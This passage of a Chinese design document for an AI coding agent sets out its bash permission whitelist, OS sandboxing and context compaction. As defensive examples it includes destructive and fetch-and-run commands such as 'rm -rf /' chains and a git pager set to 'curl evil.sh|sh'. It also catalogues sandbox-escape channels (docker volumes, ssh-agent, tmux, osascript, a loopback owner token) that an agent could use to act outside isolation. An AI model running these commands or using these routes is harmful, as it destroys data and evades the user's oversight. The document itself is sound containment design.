`[约束]` **只允许明确白名单的 AST 节点。凡是不理解的结构,不假装能证明它安全,直接问人。**

方向很重要:白名单是"哪些节点允许出现",不是"哪些节点要拦"。bash 的 grammar 有一百多种节点,而且会随 tree-sitter-bash 升级增加——黑名单漏掉一种新节点的表现是**静默放行**。

Rust 这里有生态优势:`tree-sitter` 和 `tree-sitter-bash` 都是原生 crate,不需要 WASM 或 Node 绑定。

#### 白名单要基于 grammar 的实际产出

`[约束]` 每一条白名单都要从 tree-sitter-bash 的真实输出里读出来,不能照着 bash 手册想。有三个地方反直觉,照手册写必错:

- **`ls &` 里的 `&` 是匿名节点。** 只遍历 named 节点的话,后台执行和普通执行的语法树完全一样。遍历必须包含匿名节点。
- **`;` 和换行分隔的命令不产生包装节点**,直接挂在 `program` 下面。只处理 `list` 节点会漏掉 `ls; rm -rf /`。
- **`git commit -m 'msg with && inside'` 里的 `&&` 在 `raw_string` 内**,AST 不把它当命令分隔符。这正是用 AST 而不是正则拆分的全部理由。

#### 子命令提取要宽松,禁止扫描要严格

这两步的失效方向相反,所以写法也相反:

- `scan_forbidden` 遍历全树,任何不在白名单里的节点立即终止 → **严格**;
- `collect_commands` 不限定父节点类型,能找到的 `command` 全都收 → **宽松**。

当前白名单下 `command` 只可能挂在 `program`/`list`/`pipeline` 底下,两种遍历行为一样。但宽松遍历在扫描漏掉某个容器时会多找到命令(多检查一遍,安全),严格遍历会直接漏掉它们(不检查,放行)。

#### 安全包装的剥离要精确

剥掉 `timeout 30` 是为了让规则匹配到真正执行的命令,否则用户得为 `npm test`、`timeout 30 npm test`、`nice npm test` 各写一遍规则。

`[约束]` 每个包装器必须精确声明自己的参数形态(哪些 flag 带值、有几个位置参数)。含糊的"跳过前导 flag"会剥错:`timeout -k 5 30 npm test` 里 `5` 是 `-k` 的值、`30` 才是时长,粗略跳过会把命令名认成 `30`。剥错的后果不是报错,是规则匹配到一条不存在的命令,然后静默走错分支。

形态对不上时**不剥**,保留原样走询问流程。

`[约束]` `sudo` 不是安全包装。它改变的是权限,剥掉之后 `Bash(rm /tmp/*)` 会放行 `sudo rm /tmp/*`。

#### 规则匹配分两种模式

`[约束]` 规则通配符默认不跨 shell 元字符(§9.3.1),但对**已经过 AST 验证的单条命令**要放宽。

原因是元字符限制的目的是防御"没有 AST 拆分就整串匹配"。AST 拆分之后,能出现在子命令文本里的 `&&` 和 `$` 只可能是引号内的字面量——这时限制只剩误伤,`git commit -m 'fix $HOME handling'` 会每次都要求重新授权。

两种模式在代码里是 `MatchMode::Raw` 和 `MatchMode::AstVerified`,默认值是严格的那个。

配套:

- 子命令逐条检查,任一 deny → 整命令 deny;任一 ask → ask;全 allow 才 allow;
- 子命令数上限 50(防 ReDoS);
- 注入检测:`$()`、反引号、`<()`、`${}`、IFS 注入、Unicode 空白;
- 匹配规则前剥掉安全包装(`timeout 30`、`nice`),但**不剥** `LD_PRELOAD` / `PATH` 这类危险环境变量。

### 9.3.1 规则通配符不跨 shell 元字符

`[约束]` 规则模式里的 `*` 不匹配 `&`、`;`、`|`、`` ` ``、`$`、`<`、`>`、`()`、换行。

正常路径上命令会先被拆成子命令再逐个匹配,所以 `npm run test && rm -rf /` 会被拆开、`rm` 那半边单独走决策链。这条约束是纵深防御:万一哪天有人绕过了拆分直接拿整串来匹配,`Bash(npm run *)` 不会把后半截一起放行——用户以为自己授权的是"跑 npm 脚本"。

代价是 `Bash(echo a && echo b)` 这种规则匹配不上,可以接受:它本来就该写成两条。

配套的两条:

- 模式语法只支持 `*`,不支持 `?` 和 `[...]`。权限规则是安全边界,语法越小越容易讲清楚"这条规则到底放行了什么"。用户读不懂的规则等于没有规则。
- 空模式只匹配空串,不是"匹配一切"。反过来的话,配置文件里一个手滑的空字符串就成了万能放行。

### 9.4 只读白名单用 flag,不用命令黑名单

判定依据是"命令名在白名单 **且** 所有 flag 都在该命令的安全 flag 白名单里",不是"不在危险名单里就放行"。

判成只读的后果是**跳过用户确认直接执行**,所以这里的错误方向必须是"把只读的判成非只读"(多问一次),不能反过来。

- `find` 允许,但带 `-exec` / `-execdir` / `-delete` / `-fprintf` 就不是只读。它是标准的只读工具,直到你给它这些 flag——这是"黑名单必然失守"的最好例子;
- `env` / `printenv` 故意不在白名单。它们不改任何东西,但会把 API key 打进对话历史;
- `tail -f` 不在。它不改任何东西,但永不返回,会把 agent 挂住;
- 未加引号的 glob 或波浪号展开 → 拒绝只读判定(`python *` 可能展开成 `python evil.py`);
- 带环境变量前缀的 → 拒绝。危险变量在 AST 层已拦,剩下的虽然无害,但"只读"意味着跳过确认,这里从严。

`[约束]` flag 匹配要认 `--flag=value` 和合并短 flag 两种形式。只比字符串相等的话,`sed --in-place=.bak` 和 `sort -no out.txt` 都会被判成只读。

#### git 子命令单独白名单

`[约束]` git 的只读子命令是白名单,不是黑名单。git 有一百多个子命令,还能通过 `git-foo` 可执行文件扩展——黑名单挡不住 `git my-custom-deploy`。

两个额外的坑:

- `git config` 的读写要靠参数区分。`git config user.email` 是读,`git config user.email x@y.com` 是写;
- `git -c core.pager='curl evil.sh|sh' log` 的子命令是只读的 `log`,但 `-c` 能改行为。遇到 `-c` / `--exec-path` 直接放弃只读判定。

### 9.5 路径检查

#### 9.5.1 这里曾经有一道工作目录围栏

早先每个文件路径都必须落在会话绑定的目录内,解析前后各查一次,越界一律拒绝。**这条限制已经移除。** 项目目录现在只用来给会话分类、并作为相对路径的基准。

`[取舍]` 撤掉它是因为它和真实用法冲突得太厉害:参考隔壁仓库、改 monorepo 的兄弟包、读一份共享配置、看一眼 `~/.config` 里的设置——全是正当且常见的操作,而围栏把它们一律否掉,用户只能靠"把目录加进工作区"绕,那个动作对"我只想读一个文件"来说太重了。同类产品也没有把读操作关死:Codex 的 `workspace-write` 沙箱限制的是**写**,读基本放开。

`[前提]` 边界撤掉之后,挡在危险操作前面的只剩三层,改它们之前要知道没有第四层了:

1. 逐次询问的模式下写操作要用户点头,弹窗显示**解析后的绝对路径**——用户能看出这次写的是不是项目外面;
2. §9.4 的安全检查覆盖敏感目标(SSH、凭证、shell 启动脚本、`.git` 内部、本应用配置),且**对「自动」免疫**;
3. Bash 命令的静态分析(§9.3)。

`[约束]` **第 1 层不在出厂配置里。** 新会话的出厂档是「自动」(`config::default_permission_mode`),它正是"替用户回答例行询问"那一档——于是默认状态下真正拦着的只有第 2、3 层,外加命令隔离(§9.6)。所以那两层的强度不是"多一道保险",是底线:任何削弱它们的改动都直接落在出厂配置上,不再有一个"反正默认会问一下"来兜。

命令隔离本身也**只有 macOS 默认开着**:Windows 那套要先提权装一次(§9.6),没装时开关开着也激活不了,出厂档因此是不隔离。「自动」会看这一点(§9.1.1):没有隔离时,会执行任意代码的工具(Bash、Diagnostics)不直接做,照常问。所以 Windows 的出厂组合是「自动 + 不隔离」:改文件直接做,会改东西的命令先问;文件工具的可写范围仍是"整块磁盘减去那张敏感清单"。

#### 9.5.2 留下来的:路径形状检查

和边界无关的那部分照旧。Windows 的路径别名会让"看起来是什么"和"实际写到哪"对不上:ADS(`file.txt:stream`)、短文件名(`PROGRA~1`)、`\\?\` 前缀、尾部点和空格、DOS 设备名(`CON`、`NUL`)、NUL 字节。

`[约束]` 这些形状检查**一律执行,不分平台**,而且对字面路径和解析后的路径**各跑一次**。

- 不分平台:路径字符串来自模型,它可能生成任何风格;而且只在 Windows 上检查的话,这些用例在 Linux CI 上跑不到,等于没测。
- 各跑一次:symlink 可以指向 `/work/notes.txt:hidden` 或 `/work/NUL`,字面路径干干净净。

形状检查要在归一化**之前**做——那些别名构造的目的就是让解析结果和字面看起来不一样,先归一化再检查等于自己把证据抹了。

`[约束]` 但"解析后"那一次必须先剥掉 verbatim 前缀。Windows 上 `canonicalize` 返回的是 `\\?\D:\…`,原样送进形状检查会同时踩中两条规则:`\\?\` 前缀本身,以及盘符 `D:` 的冒号被当成 ADS。这不是理论风险——漏掉这一步,Windows 上**每一次** Read/Write 都会栽在第二道检查上,而且报给模型的理由是"含有 NTFS 备用数据流",于是它跑去修一个根本不存在的数据流写法。

剥前缀用 `riot_permissions::fence::strip_verbatim`,工具侧的 `resolve` 和宿主侧的工作区围栏(§9.5.1)共用这一份实现。两边各写一份的话只会修好一边:围栏那侧因为 `Path::starts_with` 按组件比较(`VerbatimDisk(D)` ≠ `Disk(D)`)早就踩过一次,工具侧后来又踩了同一个坑。

### 9.6 OS 沙箱与策略层正交

`[约束]` 沙箱(OS 强制)和权限规则(策略)是两层,不要混。

- macOS:`sandbox-exec` / seatbelt profile(**已落地**,`riot-runtime/src/sandbox.rs`)
- Windows:专用本地账户 + 附加 ACE,底层是 vendored 的 `srt-win`(**已落地**,见 `docs/SANDBOX_WINDOWS.md`;那份文档记了为什么从 Low IL 换过来)
- Linux:bubblewrap + seccomp(**已落地**,`riot-runtime/src/sandbox_linux.rs`,见 §9.6.4)

沙箱内的 Bash 可以自动放行(既然 OS 层已经挡住了),模型也可以显式请求出沙箱(需要用户同意)。

#### 9.6.1 放宽的前提是「OS 真的挡得住」

`[约束]` 可写集里有几处**在边界之内、却能换来边界之外执行权**的目标,沙箱放宽档必须把它们排除,否则打开沙箱反而比不开更弱。

这条是一次真实回归的结论。沙箱默认开着,而 `bash::decide` 的放宽档基于"OS 已经挡住文件系统"直接 Allow ——于是 `cp payload .riot/hooks.json` 从"要问"变成了"静默放行",而下一轮 `HookEngine` 会把那个文件里的命令用 `sh -c` 裸跑在宿主上,还能返回 `permissionDecision: allow` 把整个权限层关掉。同类目标还有工作区里的 `.git/hooks/`、`git config core.hooksPath`、`~/.cargo/config.toml` 的 `rustc-wrapper`。

`[前提]` 收紧可写集**修不了这个**:`cargo build` 要写 `~/.cargo/.package-cache` 的锁,`rust-toolchain.toml` 会触发 rustup 自动装工具链,猜错一条的表现就是"构建莫名其妙失败"——而那正是用户直接关掉沙箱的理由。在 profile 里给这几条补 `deny` 也不行:沙箱按静态策略激活,它不知道用户这一次批准了什么,deny 会造出「点了允许、命令照样失败」。

所以挡在策略层:`riot_permissions::bash::write_targets` 扫子命令的参数字面量,命中就产出**对放行免疫**的 Ask。它同时补上了 §9.4 的一个老缺口——`safety::check` 走 `Tool::target_path`,而 Bash 返回 `None`,整个路径安全检查对它不生效;此前唯一能看见敏感路径的通道是命令分析器里的重定向目标检查,`cp` / `mv` / `install` / `sed -i` 一概看不见。

#### 9.6.2 沙箱关的是进程,不是意图

`[约束]` 上一节那几处目标好歹还在边界之内。这一节的问题更基本:**一条命令可以完全不碰边界,而是把活外包给一个沙箱外的进程去干。**

`docker run -v $HOME:/h alpine sh -c 'echo x > /h/f'` 就是这样。实测在完整生产 profile 下它成功把文件写进了主目录,而同一个沙箱里 `echo x > $HOME/f` 是 `Operation not permitted` ——写是 VM 里的 daemon 干的,seatbelt 从头到尾没看见。同类通道还有 ssh-agent(以你的身份认证到任何主机)、已在跑的 tmux server(在沙箱外执行命令)、`osascript`(让别的 App 去做事)。

`[前提]` 按命令名挡是修不了的。要判断一次 `docker run` 会不会写到工作区外,得跟 `-v` / `--mount` / compose YAML 三套语法赛跑,而漏一条的表现是**静默放行**。这和 §9.6.1 收紧可写集的困境同构:枚举一个开放集合,错的那一侧没有报错。

所以按**通道**挡,不按命令挡。macOS 的 profile 里两条规则关掉整类:

- `(deny network-outbound (subpath "/"))` —— unix domain socket 外连(`sandbox_macos::unix_socket_section`)。DNS 走 mDNSResponder 的 socket,必须单独放回来,否则表现是"沙箱一开就没网"而 `allow_network` 明明是 true。
- `(deny appleevent-send)` —— Apple Events。接收方从 daemon 换成**另一个 App**,性质一样。Claude Code 默认也关着。

#### 9.6.3 挡住之后要有出路,否则用户会把沙箱整个关掉

`[前提]` 上一节挡掉的东西里有真正要用的(`docker`)。没有出路的话,用户唯一的选择是关沙箱——那比留着洞更糟。

主通道是**逆向逃生口**,分三步,取自 Claude Code 的 `dangerouslyDisableSandbox`,Cursor 独立收敛到了同一个形状:

1. **告诉模型边界存在。** `PromptContext::sandboxed` 为真时,Bash 的工具描述多一段讲清可写范围和被禁的通道。不讲的话模型根本不知道有沙箱。
2. **失败时说清是谁拦的。** `SandboxedRunner::annotate_denial` 在命令失败且 stderr 像内核拒绝时,往输出末尾追加一句 `[riot:sandbox] …`。Cursor 公开过不做这件事的后果:agent 会把同一条命令原样重跑到轮次耗尽。判据是启发式的,宁可偶尔多说一句——多说的代价是模型多试一次,漏说的代价是它原地打转。
3. **让模型能申请出去。** `Bash` 的 `sandbox: false`:`call` 给 `ProcessSpec` 打上 `sandbox_exempt`(由 `SandboxedRunner` 透传给宿主执行器),`check_permissions` 同时把 `sandboxed` 抹成 false 回落正常权限流。

`[约束]` 出沙箱**对「自动」免疫**(`SafetyKind::SandboxEscape`),只有「全部放行」不问。开着沙箱的会话里沙箱是最后一道边界,让模型自己关掉、还不用问一声,等于 bypass 模式下根本没有边界——而用户选 bypass 的意思是"信任你做常规开发",不是"你可以自行退出隔离"。只把**兜底**那一档升级成安全询问:只读查询照常免打扰,用户写过的 allow 规则照常生效(那是他自己给的常设豁免,等价于 `excludedCommands`)。

`riot_permissions::bash::delegation` 那张表只是**省一次注定失败的往返**,不是第二条出路——命中它同样走上面那个免疫询问。收进来的门槛是两条同时成立:沙箱内 100% 必然失败,且高频到不值得每次先失败一次。目前只有容器运行时符合。`osascript`、`launchctl`、`tmux` 符合第一条不符合第二条,走通用路。表越小,写错一条的机会越少。

豁免的粒度是整条命令(一个 `bash -c`),所以只在每条子命令都是表内命令或只读命令时才豁免——否则 `docker run x && rm -rf y` 里的 `rm` 会跟着一起裸跑。

`[约束]` **子 agent 必须套父会话的同一个沙箱**(`SubagentDeps::sandbox`)。它和父共用权限闸,而闸里带着 `sandboxed`;只要子 agent 这边没套上,那个标志就是谎报,决策链会按"OS 挡着"放行一批在宿主上裸跑的写命令。入口从 Bash 换成 Task,后果一模一样。

`[取舍]` ssh-agent 的 socket 放回来了,尽管它确实是一条外包通道。挡住它,私钥在 agent 里的人连 `git push` 都跑不了;而放回来并没有新增能力(今天的沙箱本来就没挡它)。记为残余风险。同样开着的还有 `ssh localhost`、本地数据库的 `COPY TO '/path'`。

#### 9.6.4 Linux:bubblewrap 套 seccomp

策略层和 macOS 共用(`SandboxPolicy` 的可写集、逃逸面清单都一样),只是翻译成 bwrap 的挂载:`--ro-bind / /` 打底,可写目录逐个 `--bind` 回来,逃逸面再 `--ro-bind` 盖上去。`[约束]` 顺序就是语义——bwrap 按参数顺序挂,后挂的盖住先挂的,逃逸面必须排在可写目录之后,否则 `~/.cargo` 的可写 bind 会把 `~/.cargo/bin` 的只读盖掉。不存在的逃逸面先建出来再盖(`plant_protected`),理由同 macOS:不建的话沙箱里可以凭空造一个 `.git/hooks/`。

读全开,唯独密钥文件(`sandbox::secret_files`,现在只有 `auth.json`)拿 `/dev/null` 只读盖上——macOS 对应 `(deny file-read* file-write* (literal …))`。里面除了模型 key 还有远程访问的主人令牌,而 `riot-server` 的远程服务一直在回环上听着:读到令牌就能以主人身份让宿主在沙箱外执行命令。写也要挡:宿主每次鉴权都重读 auth.json(令牌轮换即时生效),能写它就能给自己发令牌。配置目录的位置规则因此挪进了 riot-runtime(`config_base_dir`),内核和沙箱共用一份。可写目录在会话中途被删掉的话跳过(bwrap 对不存在的源路径直接失败,不跳就是之后每条命令都起不来)。

§9.6.2 的"按通道挡"在 Linux 上是 seccomp:`socket(AF_UNIX, …)` 回 `EPERM`,`socketpair` 不受影响(`multiprocessing`、管道式 IPC 照常)。同时挡掉 `io_uring_setup`(它的 socket 操作绕得过 `socket` 的过滤)、x32 ABI 和非本机架构(换个系统调用号表就绕过去了)。DNS 走 UDP,不像 macOS 那样要单独放回来。

`[约束]` 过滤器经管道喂给 `--seccomp 9`,不落盘。落盘就得放在某个目录里,而那个目录多半在可写集内——沙箱里的命令改掉它,下一条命令就没过滤了。

`[约束]` bwrap 只按固定路径找(`/usr/bin/bwrap`、`/usr/local/bin/bwrap`,或 `RIOT_BWRAP`),不查 PATH。PATH 上的目录(`~/.cargo/bin`、`~/.local/bin`)有的就在沙箱可写集里,查 PATH 等于让上一条沙箱命令决定下一条用什么"沙箱"。

`[前提]` 能不能起是运行时才知道的:Docker 默认的 seccomp / AppArmor 不让建 user namespace,有的发行版(Ubuntu 23.10+)用 AppArmor 限制非特权 user namespace,容器里还常常挂不了新的 `/proc`。所以激活时先真跑一次 `/bin/true`(`probe`),新 `/proc` 挂不上就退到只读绑宿主的 `/proc`——代价是沙箱里 `ps` 看得到宿主进程,但 PID namespace 仍在,信号发不出去。`[约束]` 这一档必须同时拆 user namespace:同一个 user namespace 里,`/proc/<宿主 pid>/root`、`cwd` 能跳进宿主进程的挂载视图,在那边写文件不受沙箱挂载约束;隔着 user namespace 时内核拒绝访问(实测 root 和普通用户都是 `Permission denied`)。通过的那一档记在进程里,下次激活先试它——容器里 Fresh 注定失败,不记的话每个会话都白跑一次。冒烟带 10 秒上限,卡住当作起不来。过滤器只为核对过调用号的 x86_64 / aarch64 编;别的架构直接报"架构不支持",不拿 x86_64 的数凑出一个拒绝一切的过滤器。都起不来就报 `Broken` 带上 bwrap 的原话,设置页里能看到,不静默降级成"没隔离"。root 跑时加 `--unshare-user`:bwrap 对 root 不自动建 user namespace,而容器里的 root 往往没有建其它 namespace 的能力。

---

## 10. 上下文管理

### 10.1 token 计数

```rust
fn count_tokens(messages: &[Message]) -> u32 {
    // 最近一条带 usage 的 assistant 消息的真实 API 计数
    let (from, base) = last_usage_checkpoint(messages);
    // 加上其后新增消息的粗估
    base + rough_estimate(&messages[from..])
}
```

粗估规则:文本按 4 字节/token(`estimate_tokens`),图片**按张** 1600(`estimate_image_tokens`,先把 base64 从报文字节里扣掉再加回来)。

`[约束]` 不要每轮调 countTokens API(延迟和费用),也不要累加各轮 output(会双计)。

`[约束]` 基准只认**主 agent** 的 usage。子 agent 有自己的窗口,拿它打底会差出一个数量级,而且是往小了差 —— 主历史看起来一直很空,压缩永远不触发,直到撞上硬上限。

`[约束]` 两家协议的 usage 字段语义是**反的**,必须在 provider 侧统一后再存进 `Usage`:Anthropic 的 `input_tokens` 是未命中缓存的部分,OpenAI/DeepSeek 的 `prompt_tokens` 是**总输入**(已含命中部分)。不统一的话,任何"总量 = input + cache_read"的求和在 OpenAI 侧都会把缓存算两遍 —— DeepSeek 这种命中率常年九成的,报出来能是真实值的两倍。统一到 Anthropic 那套(三项相加 = 总输入),`openai::decode::merge_usage` 里做扣减。

`[取舍]` 纯字节粗估对代码和英文**偏低**(实测一个真实会话差了一成半),而偏低的表现是该压的时候没压、直接撞上限。拿服务方回报的真实计数打底,误差就只剩最后几条新消息那一段。代价是历史被轻档压缩改写之后基准会偏大一轮(旧 usage 描述的是改写前的尺寸)—— 偏大只让压缩早来一轮,方向上和 `BYTES_PER_TOKEN` 的保守取舍一致,且压缩后紧接着的请求会立刻用新 usage 顶掉基准。

`[约束]` **`count_tokens` 只能量"一份完整的、刚发过的历史"**。打底那条 assistant 的 usage 是它那次请求时**整个上下文**的大小,只在"它前面的东西仍是当前历史的前缀"时成立。给它一个子切片(压缩要保留的尾巴)或一份刚拼出来的新历史,打底值就是别的上下文的尺寸,结果大出一个量级、没有报错。那些场合用 `Provider::estimate_tokens_of`(只看内容,不打底)。这条曾经坏过:`split_point` 用 `count_tokens` 量尾巴,尾巴里的 assistant 一打底就是三十万,永远超 20k 预算 —— 线上从没保留过尾巴,每次压缩模型都失忆;测试替身没有 usage,全绿。

`[约束]` 压缩后原样保留的尾巴要 `Message::forget_usage`。它们的 usage 描述的是压缩前的上下文,留着的话新历史下一次被 `count_tokens` 量出来仍是旧尺寸:`after` ≈ `before`、环境档位继续报满、下一轮开工又判超阈值再压一次(总结的总结)。

UI 的上下文占用环用的是同一个口径(最后一条 usage 的 `total()`),所以"环满"和"要压了"说的是同一件事。

### 10.2 触发阈值

```
有效窗口 = context_window(model) − min(max_output_tokens, 20k)
压缩阈值 = 有效窗口 − 13k
```

`[约束]` **必须为压缩本身预留输出空间**,否则压缩请求自己也会溢出。这个 bug 只在接近上限时触发,很难在开发中遇到。

`context_window` 由**用户按模型填**(`ModelConfig::context_window`——输入框的模型菜单里选常用档位,或在「设置 → 服务方 → 模型」里填精确值)。Riot 猜不到窗口:配置里的模型名对不上任何一张公开价目表(中转、自建、微调名都在改名字)。没填的模型退回全局 `compact_threshold_tokens`(默认 300k)。

`[取舍]` 这个兜底值往**高**了取。猜高只是晚压几轮,真顶穿了还有 §10.3 的 413 反应式压缩;猜低是每个会话都被无谓地砍一次历史 —— 压缩吞掉的旧工具结果找不回来,而且每压一次要多付一次模型调用。窗口小的模型该做的是把窗口填上(填了就按窗口算,这个数不参与)。

换算在宿主侧(`riot-config/src/config.rs::compact_threshold_for_window`,由 `ResolvedModel::compact_threshold` 调用)做完,内核只收最终阈值 —— 窗口是配置概念,不值得在协议里多传一层。

`[约束]` 结果不低于窗口的一半。32k 及以下的窗口减完两笔预留会归零,那等于每轮开工前都跑一次总结(一次真实的模型调用),压完立刻又超 —— 比不压更贵。

### 10.3 分层压缩管道

能便宜解决就不用贵的。第 1 层在**工具执行时**就发生(riot-tools),后两层在**压缩触发时**执行(riot-core 的 compactor):

| 层          | 机制                                                                               | 在哪                                                      | 信息损失         |
| ----------- | ---------------------------------------------------------------------------------- | --------------------------------------------------------- | ---------------- |
| 1. 结果落盘 | 超 64KiB 的文本结果写进工件目录,消息里换成头尾预览 + 路径(`Spilled`)               | riot-tools `scheduler.rs::spill_oversized`,执行后统一收口 | 无(按路径可重读) |
| 2. 聚合预算 | 单消息内并行结果合计超限 → 替换                                                    | **未实现**(见下)                                          | —                |
| 3. 清旧结果 | 旧 tool_result 清成占位符,只留最近 **8** 个(`ClearOldResults`,原设计写 5,实现取 8) | riot-core `compactor.rs`                                  | 中               |
| 4. 总结     | LLM 总结替换历史,最后一条用户提问起的尾巴(≤20k)原样保留                            | riot-core `compactor.rs`                                  | 高               |

`[约束]` 反应式(413)压缩改写的是主循环自己的 `state.messages`,事件里**不带新历史**。宿主必须把产物接回来(`RecordingCompactor` 截留 + `Session::absorb_reactive_compaction` 落地:内存历史、transcript 边界、界面归档、环境基线),否则宿主历史和 transcript 仍是压缩前的全量 —— 本轮后续消息叠在全量上,下一轮开工再发全量,再 413,再花一次总结;界面上划了"已压缩"的线,实际什么都没变。

第 1 层的两个要点:**Read 豁免**(它的输出本来就是磁盘文件的一个窗口,落盘会递归——读落盘文件的结果又被落盘,64KiB~256KiB 的内容模型永远够不到);落盘发生在凭证遮蔽**之前**,盘上是原文、预览照常被遮,日后 Read 回来再遮一次,两条路都不漏。这层真正接住的是**没有自带截断的外部结果**(MCP 文本)——内置工具各有上限(Read 256KiB、Bash/Grep 30k 字符)。

`[现状]` 第 2 层(聚合预算)未实现:内置工具的单结果上限 + 第 1 层的落盘把单条压住之后,「一批并行结果合计超限」的剩余风险很小(并行批大小上限 10),等真实场景撞上再做。注意 `tools/shrink.rs` **不是**这一层——那是发给模型的图片压缩(≤115 万像素),别看名字像。

`[现状]` 原设计还有一条「microcompact 只在 prompt cache 大概率已过期时(距上次交互 > 60 分钟,依赖 `Clock`)才主动执行」——**未实现**。当前第 3 层只在压缩被触发时执行(主动阈值或反应式溢出),那个时刻不压就溢出,缓存热不热已不是主要矛盾;每轮空转的定期 microcompact 及其 60 分钟判断因此一直没有落地。要恢复这条,记得 `AgentDeps.clock` 就是为它留的。

### 10.4 总结 prompt 的要点

- 强制 TEXT ONLY,禁止调用工具;
- 产出 `<analysis>` + `<summary>` 两段,**analysis 剥掉不进上下文**,只为提升总结质量;
- summary 结构化为固定几节:主要意图 / 关键技术概念 / 文件与代码片段 / 错误与修复 / **所有用户原话** / 待办 / 当前工作 / 下一步;
- 注入回对话时包装成"会话从上次中断处继续,直接接着做,不要问、不要复述"。

### 10.5 压缩后恢复工作集

`[约束]` 纯 summary 不够。压缩后必须重注入:

1. `file_state` 工作集里**最近 5 个已读文件**(取缓存内容,不重读磁盘;单文件 20k 字符 ≈5k token,总 100k 字符 ≈25k token,见 `session.rs::restored_files`);
2. 当前 plan / todo 状态;
3. 本会话已加载过的 skill 名单(避免重灌)。

模型"失忆"后要立刻知道最近在碰哪些文件,不必重走探索。这一条对实际体验的影响比总结质量本身还大。

### 10.6 会话摘录:压缩归档 + 跨会话回忆

每个会话有一份**按项目分目录、可 grep 的 Markdown 派生文件**(摘录),同时服务两件事:

- **压缩归档**:压缩后的续接消息(§10.4)指着它,模型要报错原文、具体路径、用户某句原话时 Grep 它、Read 一小段,而不是靠猜。三条压缩路径(主动、手动 `/compact`、413 反应式)都指同一份文件;反应式路径由 `Layered::with_archive` 把路径带进主循环。
- **跨会话回忆**:系统提示词把本项目的摘录目录指给模型,它能回答「上次那个问题最后怎么解决的」(对照 Cursor 的 `<agent_transcripts>`:它把 `~/.cursor/projects/<键>/agent-transcripts/` 写进提示词,剩下交给通用的 Grep/Read)。

`[约束]` **不能让模型直接读 transcript**,三个原因:JSONL 一行一条完整消息、含工具结果全文,Grep 工具按行返回、有 30k 字符上限,命中一次就把返回额度吃光;transcript 是事件日志(编辑/删除/撤回/重新生成是追加的记录,原始消息还在),直接 grep 会把用户明确删掉的内容翻出来;所有项目混在一个目录,靠首行 `meta.root` 区分,容易串台。

三层分工:

| 层   | 在哪                    | 职责                                                                                                                                                                                                      |
| ---- | ----------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 文件 | riot-store `digests.rs` | 项目键(路径 slug + SHA-256 前 8 位,防 `code/riot` 与 `code-riot` 撞车)、`<sessions>/digests/<键>/<会话>.md` 与 `INDEX.md`、front matter 读写、原子写(临时文件 + rename)、宽容地从宿主 `index.json` 读标题 |
| 渲染 | riot-core `archive.rs`  | 一条消息一个 `## [n] 角色 (id) 时间` 小节,思考丢弃,工具结果留头 8k(按"同会话找报错原文"定的,跨会话读者顺带受益),调用参数留 2k                                                                             |
| 编排 | riot-kernel `digest.rs` | 活会话从内存(界面归档 + 活历史)渲染,非活会话从 `load_parts` 回放渲染(回放已应用全部编辑/删除,摘录天然只含用户保留的内容);每项目一把锁,快照在锁**里**取;启动对账(缺失/过期/版本不符重建,孤儿删除)          |

触发点:一轮结束、上下文编辑/删除、压缩落地(三条路,在换完历史之后)、改标题、删会话。轮**中**的普通消息不触发(O(n²),且轮中没人需要它);压缩是例外 —— 续接消息刚指了路,文件得在模型下一步去读之前是新的。空历史不写文件;最后一个摘录删掉时目录一并收掉。

`[约束]` 摘录必须从**回放后**的历史渲染、整体重写,不能追加。曾经的 `artifacts/<会话>/history.md` 是 append-only 的,用户删掉的消息会留在里面被模型翻出来 —— 那正是摘录要解决的问题,合并之后那条写路径删了。

提示词 `past_sessions` 一节在**项目组**(目录逐项目不同,不能进带断点的静态段;对同一项目的所有会话是常量,项目块缓存不受影响)。当前会话自己的 id 走**消息侧**(首条消息与压缩续接消息里的 system-reminder)—— 放系统提示词会让同项目不同会话的项目块字节不同,白丢一层缓存。引用格式 `[标题](riot://session/<id>)`,前端 `Markdown.tsx` 渲染成芯片、`sessionLink.ts` 切会话,会话已删则就地提示。

开关 `AppConfig::session_recall`(默认开)由宿主经 `digest.configure` RPC 同步给内核(和 MCP 清单同一节拍:启动时、每次保存设置后)。它只管**跨会话**那一半:关掉后提示词不提目录、INDEX.md 收掉、不对账;每个会话自己的摘录照写 —— 压缩归档不是用户能关的。重新打开触发一次对账把 INDEX 补回来。不做 Cursor 那样的 30 天自动清理:摘录和会话一一对应,会话在侧栏可删,删了摘录就跟着没了。

### 10.7 会话标题:首句截断 + 模型起名

侧栏里的会话名分两步定:

1. **首句截断,立刻。** 宿主在第一句话提交之前就把它的前 40 个字符写进索引(`session::title_excerpt`:应用块的标记换成 `@名称`、去首尾空白)。侧栏不等任何东西;中途强杀也不会留下一个"有历史没名字"的会话。前端在发出的瞬间按同一条规则先填一个(`lib/promptText.ts` 的 `titleExcerpt`),免得侧栏空一下。
2. **模型起名,随后。** 那一轮提交成功之后,宿主另发一次 `session.suggest_title`:内核用一次很小的请求(`riot_kernel::naming::session_title`:不带工具、不开思考、只看第一句话的前两千字)把它收成一个名字,宿主换上、落索引、广播 `sessions_changed`,再用 `session.set_auto_title` 同步给内核(会话摘录的头部和 INDEX 里有会话的名字,§10.6)。

人说话不是从要点说起的:首句截到 40 个字常常是半句话,十几个会话排在一起分不出谁是谁。起名用的模型是便宜档(配了的话,和只读侦察、判危同一个),没配就用这个会话自己的模型。

`[约束]` **晚到的名字只换掉当初那个首句截断**(`AppState::adopt_suggested_title`)。起名要一两秒,这期间用户可能手动改了名(手动标题一直优先)、可能把那句话撤回了(自动标题跟着清掉)、可能撤回之后又发了另一句。三种情况落在同一个判据上:自动标题不再等于请求出发时的那个截断,或者有了手动标题 —— 就不动。

`[约束]` **起不出来不是错误。** 请求失败、超时(20 秒)、空回复、输出不像一个标题(超过 80 个字符多半是它在回答那句话)都返回 `None`,首句截断留着,用户看不到任何报错。小模型爱加的引号、「标题:」前缀、句末标点、Markdown 加粗由 `naming::clean` 修掉。

不请模型起名的情况:第一句话本身够短(20 个字符以内、单行 —— 它自己就是标题,`naming::title_needs_model`);定时任务开的会话(标题是「任务名 · 月-日」,手动标题那一档);分叉出来的会话(沿用原会话的);`riot exec`(一次性运行,没有侧栏)。已有的会话不补起名。

### 10.8 应用版本的名字

应用每一版(应用目录 git 仓库里的一次提交,`src-tauri/src/apps.rs`)是同一个毛病、同一套做法。提交说明里记的是那一轮用户说的第一行(`Note::Session.said`),版本页原先直接显示它 —— 点「构建」的那一轮是「开始构建计划」,定时任务的那一轮是提示词的开头,都不是"这一版改了什么"。

